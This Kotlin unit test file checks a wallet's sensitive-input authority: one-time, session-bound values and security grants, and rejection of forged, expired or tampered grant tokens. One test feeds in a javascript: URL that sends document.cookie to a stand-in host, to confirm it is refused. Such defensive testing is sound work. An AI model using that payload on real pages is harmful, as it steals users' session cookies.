/*
 * Copyright 2026 Sphereon International B.V.
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 */

package com.sphereon.wallet.interaction.impl

import com.sphereon.data.store.kv.KvStoreConfig
import com.sphereon.data.store.kv.KvStoreScopeBinding
import com.sphereon.data.store.kv.memory.InMemoryKvBackingStorageImpl
import com.sphereon.data.store.kv.memory.InMemoryKvStoreFactoryImpl
import com.sphereon.wallet.interaction.WalletInteractionSensitiveInputPurpose
import com.sphereon.wallet.interaction.WalletInteractionSessionId
import com.sphereon.wallet.interaction.WalletSecurityAssurance
import com.sphereon.wallet.interaction.WalletSecurityGrant
import com.sphereon.wallet.interaction.WalletSecurityGrantIssuerVerifier
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.test.runTest
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertNull
import kotlin.test.assertTrue
import kotlin.time.Clock
import kotlin.time.Duration.Companion.hours
import kotlin.time.Instant

class StoreBackedWalletInteractionSensitiveInputAuthorityTest {
    @Test
    fun typedAuthorizationConsumePreservesWrongKindWrongSessionAndMalformedReferences() = runTest {
        val authority = StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore())
        val session = WalletInteractionSessionId("session-a")
        val valid = authority.register(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
            "https://issuer.example/authorize")
        val callback = authority.register(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_CALLBACK,
            "http://127.0.0.1/callback?code=real-test-value")
        val malformed = authority.register(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
            "/relative/authorization")
        assertNull(authority.consumeAuthorizationHandoff(session, callback))
        assertNull(authority.consumeAuthorizationHandoff(WalletInteractionSessionId("session-b"), valid))
        repeat(2) {
            assertFailsWith<IllegalArgumentException> { authority.consumeAuthorizationHandoff(session, malformed) }
        }
        assertEquals("http://127.0.0.1/callback?code=real-test-value",
            authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_CALLBACK, callback))
        assertEquals("https://issuer.example/authorize", authority.consumeAuthorizationHandoff(session, valid))
        assertNull(authority.consumeAuthorizationHandoff(session, valid))
    }

    @Test
    fun valuesAreSessionAndPurposeBoundAndConsumedOnce() =
        runTest {
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore())
            val session = WalletInteractionSessionId("session-a")
            val otherSession = WalletInteractionSessionId("session-b")
            val ref =
                authority.register(
                    session,
                    WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE,
                    "417901",
                )

            assertNull(authority.consume(otherSession, WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE, ref))
            assertNull(authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_CALLBACK, ref))
            assertEquals(
                "417901",
                authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE, ref),
            )
            assertNull(authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE, ref))
        }

    @Test
    fun securityGrantIsAuthorityIssuedSessionBoundAndConsumedOnce() =
        runTest {
            val fixedClock = object : Clock {
                override fun now(): Instant = Instant.fromEpochSeconds(1_800_000_000L)
            }
            val authority =
                StoreBackedWalletInteractionSensitiveInputAuthority(
                    InMemoryWalletInteractionPrivateSessionStore(),
                    clock = fixedClock,
                )
            val session = WalletInteractionSessionId("session-a")
            val issuedGrant =
                WalletSecurityGrant(
                    grantId = "grant-a",
                    assurance = WalletSecurityAssurance.USER_PRESENT,
                    expiresAtEpochSeconds = 1_800_000_300L,
                    evidence =
                        mapOf(
                            "challenge_id" to "challenge-a",
                            "wallet_unit_id" to "unit-a",
                            "operation_binding" to "op-a",
                        ),
                )
            val token = authority.issueSecurityGrant(session, issuedGrant)
            val submitted =
                issuedGrant.copy(
                    // Attempted assurance escalation must be ignored; authority uses issued record strictly.
                    assurance = WalletSecurityAssurance.PASSKEY,
                    evidence = issuedGrant.evidence + (StoreBackedWalletInteractionSensitiveInputAuthority.GRANT_TOKEN_EVIDENCE_KEY to token),
                )
            val ref = authority.registerSecurityGrant(session, submitted)

            // Reusing the same grant token a second time is rejected (single-use issuance)
            assertFailsWith<IllegalArgumentException> {
                authority.registerSecurityGrant(session, submitted)
            }
            assertNull(authority.consumeSecurityGrant(WalletInteractionSessionId("session-b"), ref))
            val consumed = authority.consumeSecurityGrant(session, ref)
            assertEquals(
                issuedGrant.copy(
                    evidence = issuedGrant.evidence + (StoreBackedWalletInteractionSensitiveInputAuthority.GRANT_TOKEN_EVIDENCE_KEY to token),
                ),
                consumed,
            )
            assertEquals(WalletSecurityAssurance.USER_PRESENT, consumed?.assurance)
            assertNull(authority.consumeSecurityGrant(session, ref))
        }

    @Test
    fun forgedUnknownExpiredOrMismatchedSecurityGrantTokensAreRejected() =
        runTest {
            var nowEpoch = 1_800_000_000L
            val mutableClock = object : Clock {
                override fun now(): Instant = Instant.fromEpochSeconds(nowEpoch)
            }
            val authority =
                StoreBackedWalletInteractionSensitiveInputAuthority(
                    InMemoryWalletInteractionPrivateSessionStore(),
                    clock = mutableClock,
                )
            val sessionA = WalletInteractionSessionId("session-a")
            val sessionB = WalletInteractionSessionId("session-b")
            val baseGrant =
                WalletSecurityGrant(
                    grantId = "grant-1",
                    assurance = WalletSecurityAssurance.PASSKEY,
                    expiresAtEpochSeconds = nowEpoch + 60,
                    evidence =
                        mapOf(
                            "challenge_id" to "challenge-1",
                            "wallet_unit_id" to "unit-1",
                            "operation_binding" to "op-1",
                        ),
                )

            // Missing grant_token is rejected
            assertEquals(
                "wallet_interaction_security_grant_token_missing",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(sessionA, baseGrant)
                }.message,
            )

            // Fabricated / unknown grant_token is rejected
            assertEquals(
                "wallet_interaction_security_grant_unknown_or_spent",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(
                        sessionA,
                        baseGrant.copy(evidence = baseGrant.evidence + ("grant_token" to "forged-token-123")),
                    )
                }.message,
            )

            // Token issued for sessionA cannot be registered on sessionB
            val tokenA = authority.issueSecurityGrant(sessionA, baseGrant)
            assertEquals(
                "wallet_interaction_security_grant_unknown_or_spent",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(
                        sessionB,
                        baseGrant.copy(evidence = baseGrant.evidence + ("grant_token" to tokenA)),
                    )
                }.message,
            )

            // Mismatched operation_binding is rejected without spending valid token
            assertEquals(
                "wallet_interaction_security_grant_binding_mismatch:operation_binding",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(
                        sessionA,
                        baseGrant.copy(
                            evidence = baseGrant.evidence + mapOf(
                                "grant_token" to tokenA,
                                "operation_binding" to "op-tampered",
                            ),
                        ),
                    )
                }.message,
            )

            // Expired token is rejected
            nowEpoch += 61
            assertEquals(
                "wallet_interaction_security_grant_expired",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(
                        sessionA,
                        baseGrant.copy(evidence = baseGrant.evidence + ("grant_token" to tokenA)),
                    )
                }.message,
            )
        }

    @Test
    fun `an unopenable authorization handoff is refused and remains consumable`() =
        runTest {
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore())
            val session = WalletInteractionSessionId("session-a")
            val ref =
                authority.register(
                    session,
                    WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
                    "javascript:fetch(\"//evil/\"+document.cookie)",
                )

            val first =
                assertFailsWith<IllegalArgumentException> {
                    authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF, ref)
                }
            assertEquals("wallet_interaction_authorization_handoff_unopenable", first.message)

            val second =
                assertFailsWith<IllegalArgumentException> {
                    authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF, ref)
                }
            assertEquals(
                "wallet_interaction_authorization_handoff_unopenable",
                second.message,
                "a refused URL must not spend the one-shot; the holder can try again",
            )
        }

    @Test
    fun `an openable authorization handoff is still one-use`() =
        runTest {
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore())
            val session = WalletInteractionSessionId("session-a")
            val url = "https://issuer.example/authorize?request=abc"
            val ref =
                authority.register(
                    session,
                    WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
                    url,
                )

            assertEquals(url, authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF, ref))
            assertNull(authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF, ref))
        }

    @Test
    fun blankInputsAreRejectedAndClearInvalidatesOutstandingRefs() =
        runTest {
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(InMemoryWalletInteractionPrivateSessionStore())
            val session = WalletInteractionSessionId("session-a")
            assertFailsWith<IllegalArgumentException> {
                authority.register(session, WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE, " ")
            }
            val ref = authority.register(session, WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE, "417901")

            authority.clear(session)

            assertNull(authority.consume(session, WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE, ref))
        }

    @Test
    fun camelCaseAndSnakeCaseBindingEvidenceKeysAreReconciledAndConflictsRejected() =
        runTest {
            val fixedClock = object : Clock {
                override fun now(): Instant = Instant.fromEpochSeconds(1_800_000_000L)
            }
            val authority =
                StoreBackedWalletInteractionSensitiveInputAuthority(
                    InMemoryWalletInteractionPrivateSessionStore(),
                    clock = fixedClock,
                )
            val session = WalletInteractionSessionId("session-camel")
            val issuedGrant =
                WalletSecurityGrant(
                    grantId = "grant-camel",
                    assurance = WalletSecurityAssurance.PASSKEY,
                    expiresAtEpochSeconds = 1_800_000_300L,
                    evidence =
                        mapOf(
                            "challengeId" to "ch-1",
                            "walletUnitId" to "unit-1",
                            "operationBinding" to "bind-1",
                            "operationHash" to "hash-1",
                            "operationType" to "HOLDER_KEY_SIGN",
                            "activationDecisionId" to "dec-1",
                        ),
                )
            val token = authority.issueSecurityGrant(session, issuedGrant)

            // Conflicting camelCase vs snake_case values in the same submission are rejected without spending token.
            assertEquals(
                "wallet_interaction_security_grant_binding_mismatch:operation_hash",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(
                        session,
                        issuedGrant.copy(
                            evidence =
                                issuedGrant.evidence +
                                    mapOf(
                                        "grant_token" to token,
                                        "operation_hash" to "tampered-hash",
                                    ),
                        ),
                    )
                }.message,
            )

            // Equivalent snake_case keys match the camelCase issued grant cleanly.
            val snakeSubmitted =
                WalletSecurityGrant(
                    grantId = "grant-camel",
                    assurance = WalletSecurityAssurance.USER_PRESENT,
                    expiresAtEpochSeconds = 1_800_000_999L,
                    evidence =
                        mapOf(
                            "grant_token" to token,
                            "challenge_id" to "ch-1",
                            "wallet_unit_id" to "unit-1",
                            "operation_binding" to "bind-1",
                            "operation_hash" to "hash-1",
                            "operation_type" to "HOLDER_KEY_SIGN",
                            "activation_decision_id" to "dec-1",
                        ),
                )
            val ref = authority.registerSecurityGrant(session, snakeSubmitted)
            val consumed = authority.consumeSecurityGrant(session, ref)
            assertEquals(WalletSecurityAssurance.PASSKEY, consumed?.assurance)
            assertEquals(1_800_000_300L, consumed?.expiresAtEpochSeconds)
        }

    @Test
    fun verifierBackedRemoteSecurityGrantUsesAuthoritativeAssuranceAndRejectsReplayAndUnverified() =
        runTest {
            val fixedClock = object : Clock {
                override fun now(): Instant = Instant.fromEpochSeconds(1_800_000_000L)
            }
            val verifier =
                WalletSecurityGrantIssuerVerifier { _, submitted ->
                    val decisionId = submitted.evidence["activationDecisionId"] ?: submitted.evidence["activation_decision_id"]
                    if (decisionId != "dec-server-verified") return@WalletSecurityGrantIssuerVerifier null
                    WalletSecurityGrant(
                        grantId = submitted.grantId,
                        assurance = WalletSecurityAssurance.PIN,
                        expiresAtEpochSeconds = 1_800_000_060L,
                        evidence = submitted.evidence + ("activation_decision_id" to decisionId),
                    )
                }
            val authority =
                StoreBackedWalletInteractionSensitiveInputAuthority(
                    store = InMemoryWalletInteractionPrivateSessionStore(),
                    clock = fixedClock,
                    grantIssuerVerifier = verifier,
                )
            val session = WalletInteractionSessionId("session-remote")

            // Unverified decision fails closed.
            assertEquals(
                "wallet_interaction_security_grant_unverified",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(
                        session,
                        WalletSecurityGrant(
                            grantId = "grant-r",
                            assurance = WalletSecurityAssurance.PASSKEY,
                            expiresAtEpochSeconds = 1_800_000_999L,
                            evidence = mapOf("activationDecisionId" to "dec-forged", "walletUnitId" to "unit-1"),
                        ),
                    )
                }.message,
            )

            // Verified server decision succeeds, enforces authoritative assurance/expiry, and rejects replay.
            val submitted =
                WalletSecurityGrant(
                    grantId = "grant-r",
                    assurance = WalletSecurityAssurance.PASSKEY, // attempted escalation ignored
                    expiresAtEpochSeconds = 1_800_009_999L, // attempted extension ignored
                    evidence =
                        mapOf(
                            "activationDecisionId" to "dec-server-verified",
                            "walletUnitId" to "unit-1",
                            "operationHash" to "hash-r",
                        ),
                )
            val ref = authority.registerSecurityGrant(session, submitted)
            assertEquals(
                "wallet_interaction_security_grant_unknown_or_spent",
                assertFailsWith<IllegalArgumentException> {
                    authority.registerSecurityGrant(session, submitted)
                }.message,
            )
            val consumed = authority.consumeSecurityGrant(session, ref)
            assertEquals(WalletSecurityAssurance.PIN, consumed?.assurance)
            assertEquals(1_800_000_060L, consumed?.expiresAtEpochSeconds)
        }

    @Test
    fun concurrentCrossInstanceVerifiedDecisionClaimIsAtomicWithBoundedTtl() =
        runTest {
            val fixedClock = object : Clock {
                override fun now(): Instant = Instant.fromEpochSeconds(1_800_000_000L)
            }
            val verifier =
                WalletSecurityGrantIssuerVerifier { _, submitted ->
                    WalletSecurityGrant(
                        grantId = submitted.grantId,
                        assurance = WalletSecurityAssurance.PASSKEY,
                        expiresAtEpochSeconds = 1_800_000_300L,
                        evidence = submitted.evidence,
                    )
                }

            // 1. Verify bounded 24-hour TTL on InMemoryWalletInteractionPrivateSessionStore
            val inMemoryStore = InMemoryWalletInteractionPrivateSessionStore(clock = fixedClock)
            val memAuthority =
                StoreBackedWalletInteractionSensitiveInputAuthority(
                    store = inMemoryStore,
                    clock = fixedClock,
                    grantIssuerVerifier = verifier,
                )
            val memGrant =
                WalletSecurityGrant(
                    grantId = "grant-ttl-1",
                    assurance = WalletSecurityAssurance.PASSKEY,
                    expiresAtEpochSeconds = 1_800_000_300L,
                    evidence = mapOf("activation_decision_id" to "dec-ttl-1"),
                )
            memAuthority.registerSecurityGrant(WalletInteractionSessionId("session-ttl-1"), memGrant)
            assertEquals(listOf(24.hours), inMemoryStore.claimTtls)

            // 2. Verify atomic conditional claim across independent authority instances sharing a KvStoreVersioning store
            val kv =
                InMemoryKvStoreFactoryImpl(InMemoryKvBackingStorageImpl()).create(
                    KvStoreConfig(id = "atomic-decision-claim-test", scopeBinding = KvStoreScopeBinding.APP),
                    execution = null,
                )
            val sharedKvStore = KvWalletInteractionPrivateSessionStore(kv)
            val raceGrant =
                WalletSecurityGrant(
                    grantId = "grant-race-1",
                    assurance = WalletSecurityAssurance.PASSKEY,
                    expiresAtEpochSeconds = 1_800_000_300L,
                    evidence = mapOf("activation_decision_id" to "dec-race-atomic-1"),
                )
            val results =
                (1..8)
                    .map { idx ->
                        async {
                            val instance =
                                StoreBackedWalletInteractionSensitiveInputAuthority(
                                    store = sharedKvStore,
                                    clock = fixedClock,
                                    grantIssuerVerifier = verifier,
                                )
                            runCatching {
                                instance.registerSecurityGrant(
                                    WalletInteractionSessionId("session-race-$idx"),
                                    raceGrant,
                                )
                            }
                        }
                    }.awaitAll()

            val successes = results.count { it.isSuccess }
            val failures = results.mapNotNull { it.exceptionOrNull() }
            assertEquals(1, successes, "Exactly one concurrent claimer may claim an activation decision")
            assertEquals(7, failures.size)
            assertTrue(
                failures.all { it is IllegalArgumentException && it.message == "wallet_interaction_security_grant_unknown_or_spent" },
                "All losing claimers must fail with wallet_interaction_security_grant_unknown_or_spent, got: $failures",
            )
        }
}
